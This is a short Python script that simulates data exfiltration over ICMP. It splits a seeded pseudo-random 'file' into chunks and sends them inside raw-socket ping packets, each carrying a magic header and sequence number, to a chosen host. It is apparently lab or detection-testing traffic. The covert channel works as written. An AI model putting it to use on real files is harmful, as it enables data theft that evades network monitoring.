"""ICMP exfiltration: a 'stolen file' smuggled out in the data field of ping (echo request) packets.

  icmp_exfil.py --host IP [--file-kb 768] [--payload 1000] [--rate 6] [--seed N]
Each echo carries a 12-byte header (magic, sequence, total) + a chunk of a seeded pseudo-random
'file' (the remote side's kernel just echoes it back, as with icmpsh/ptunnel-style tools).
Needs a raw socket (CAP_NET_RAW). Lab use only.
"""

import argparse
import random
import socket
import struct
import sys
import time

sys.path.insert(0, "/lab")
from labnet import icmp_echo  # noqa: E402

p = argparse.ArgumentParser()
p.add_argument("--host", required=True)
p.add_argument("--file-kb", type=int, default=768)
p.add_argument("--payload", type=int, default=1000)
p.add_argument("--rate", type=float, default=6.0)
p.add_argument("--seed", type=int, default=1)
a = p.parse_args()
rng = random.Random(a.seed)
data = rng.randbytes(a.file_kb * 1024)
chunk = a.payload - 12
total = (len(data) + chunk - 1) // chunk
ident = rng.randint(1, 0xFFFF)
sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
for seq in range(total):
    body = b"EXF1" + struct.pack("!II", seq, total) + data[seq * chunk:(seq + 1) * chunk]
    sock.sendto(icmp_echo(ident, seq & 0xFFFF, body), (a.host, 0))
    time.sleep(1.0 / a.rate)
print(f"icmp exfil: {len(data) / 1024:.0f} KB in {total} echo requests of {a.payload} B to {a.host}")
